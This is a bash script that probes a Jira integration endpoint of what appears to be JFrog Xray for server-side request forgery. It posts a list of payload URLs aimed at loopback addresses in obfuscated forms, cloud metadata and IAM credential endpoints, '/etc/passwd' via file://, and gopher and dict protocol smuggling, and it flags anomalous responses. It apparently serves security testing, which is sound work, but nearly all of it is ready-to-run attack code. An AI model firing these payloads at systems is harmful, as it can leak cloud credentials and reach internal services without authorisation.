#!/bin/bash
#
# SSRF probe script — tests various URL patterns against the Xray Jira
# integration endpoint to detect SSRF vulnerabilities.
#
set -euo pipefail

: "${JF_URL:?Set JF_URL}"
: "${JF_USER:?Set JF_USER}"
: "${JF_PASSWORD:?Set JF_PASSWORD}"

echo "====================================="
echo " SSRF Vector Testing"
echo " Target: ${JF_URL}"
echo "====================================="
echo ""

VECTORS=(
    "http://127.0.0.1:8080"
    "http://localhost:8080"
    "http://0.0.0.0:8080"
    "http://[::1]:8080"
    "http://169.254.169.254/latest/meta-data/"
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    "http://metadata.google.internal/computeMetadata/v1/"
    "http://100.100.100.200/latest/meta-data/"
    "http://169.254.170.2/v2/credentials"
    "http://2130706433"
    "http://0x7f000001"
    "http://017700000001"
    "http://127.1"
    "http://0177.0.0.1"
    "http://127.0.0.1.nip.io"
    "file:///etc/passwd"
    "gopher://127.0.0.1:25/_HELO"
    "dict://127.0.0.1:11211/stat"
)

for url in "${VECTORS[@]}"; do
    echo "──────────────────────────────────────"
    echo "[>] Testing: ${url}"
    echo ""

    response=$(curl -s -o /dev/null -w "%{http_code}|%{time_total}|%{size_download}" \
        -u "${JF_USER}:${JF_PASSWORD}" \
        -X POST "${JF_URL}/api/v1/ticketing/jira-integrations" \
        -H "Content-Type: application/json" \
        -d '{
            "connection_name": "ssrf-probe-'"$(date +%s)"'",
            "auth_type": "basic",
            "username": "probe@test.com",
            "password": "probe",
            "installation_type": "server",
            "jira_server_url": "'"${url}"'",
            "skip_proxy": true
        }' 2>/dev/null || echo "000|0|0")

    IFS='|' read -r code elapsed size <<< "$response"
    echo "    HTTP ${code}  |  ${elapsed}s  |  ${size} bytes"

    if [ "$code" != "400" ] && [ "$code" != "403" ]; then
        echo "    ⚠️  INTERESTING — expected 400/403, got ${code}"
    fi
    echo ""
done

echo "====================================="
echo " SSRF probing complete."
echo " Review responses above for anomalies:"
echo "   - Non-400/403 status codes"
echo "   - Timing differences (blind SSRF)"
echo "   - Larger response sizes (data leak)"
echo "====================================="
